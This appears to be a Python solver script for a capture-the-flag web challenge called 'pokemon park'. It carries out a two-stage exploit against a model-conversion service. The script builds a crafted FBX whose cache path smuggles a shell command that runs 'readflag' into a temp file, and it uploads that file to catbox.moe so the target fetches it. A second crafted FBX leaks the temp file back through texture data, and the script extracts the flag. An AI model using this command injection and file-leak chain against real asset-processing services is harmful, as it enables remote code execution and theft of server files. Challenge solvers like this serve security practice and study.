#!/usr/bin/env python3
from __future__ import annotations

import argparse
import base64
import json
import re
import secrets
import subprocess
import sys
import tempfile
import urllib.parse
import urllib.request
from pathlib import Path

HERE = Path(__file__).resolve().parent
FLAG_RE = re.compile(rb"SEKAI\{[^}\x00]{1,300}\}")


def run(argv: list[str]) -> None:
    subprocess.check_call(argv, cwd=HERE)


def upload_catbox(path: Path) -> str:
    boundary = "----pkmnpark" + secrets.token_hex(12)
    body = bytearray()
    body += f"--{boundary}\r\n".encode()
    body += b'Content-Disposition: form-data; name="reqtype"\r\n\r\nfileupload\r\n'
    body += f"--{boundary}\r\n".encode()
    body += (
        f'Content-Disposition: form-data; name="fileToUpload"; filename="{path.name}"\r\n'
        "Content-Type: application/octet-stream\r\n\r\n"
    ).encode()
    body += path.read_bytes()
    body += f"\r\n--{boundary}--\r\n".encode()
    req = urllib.request.Request(
        "https://catbox.moe/user/api.php",
        data=bytes(body),
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=60) as resp:
        url = resp.read().decode().strip()
    if not url.startswith("https://"):
        raise RuntimeError(f"upload failed: {url!r}")
    return url


def fetch_model(host: str, payload_url: str) -> bytes:
    api = host.rstrip("/") + "/api/model?filename=" + urllib.parse.quote(payload_url, safe="")
    with urllib.request.urlopen(api, timeout=240) as resp:
        body = resp.read()
    data = json.loads(body)
    return base64.b64decode(data["glb"])


def main() -> int:
    ap = argparse.ArgumentParser(description="Two-stage pokemon park live solver")
    ap.add_argument("host", help="fresh challenge instance base URL")
    ap.add_argument("--seed", type=Path, default=HERE / "seed_pm0343_00.fbx")
    args = ap.parse_args()

    tag = "pkmnflag_" + secrets.token_hex(4)
    # Avoid literal slash characters inside the shell command after the driver prefix.
    base = f"/tmp/@/bin/sh:;${{PWD%app}}readflag>${{PWD%app}}tmp${{PWD%app}}{tag};#"

    with tempfile.TemporaryDirectory(prefix="pkmnpark-") as td:
        work = Path(td)
        cache_fbx = work / f"cache_{tag}.fbx"
        leak_dir = work / "leak"

        run(
            [
                sys.executable,
                str(HERE / "make_cache_exec_payload.py"),
                str(args.seed),
                str(cache_fbx),
                "--cache-xml",
                base + ".xml",
                "--cache-data",
                base,
                "--cache-file-type",
                "2",
                "--data-hex",
                "01020304",
            ]
        )
        cache_url = upload_catbox(cache_fbx)
        fetch_model(args.host, cache_url + "#file:///app/models/pm0001_00.glb")

        run(
            [
                sys.executable,
                str(HERE / "make_texture_leak2.py"),
                str(args.seed),
                str(leak_dir),
                "/tmp/" + tag,
                "--modes",
                "no_video_aggressive",
            ]
        )
        leak_fbx = leak_dir / f"{args.seed.stem}_no_video_aggressive.fbx"
        leak_url = upload_catbox(leak_fbx)
        glb = fetch_model(args.host, leak_url + "#file:///app/models/pm0001_00.glb")

    matches = sorted({m.group(0).decode("ascii") for m in FLAG_RE.finditer(glb)})
    if not matches:
        raise RuntimeError(f"no SEKAI flag found in returned GLB for temp file /tmp/{tag}")
    print(matches[0])
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
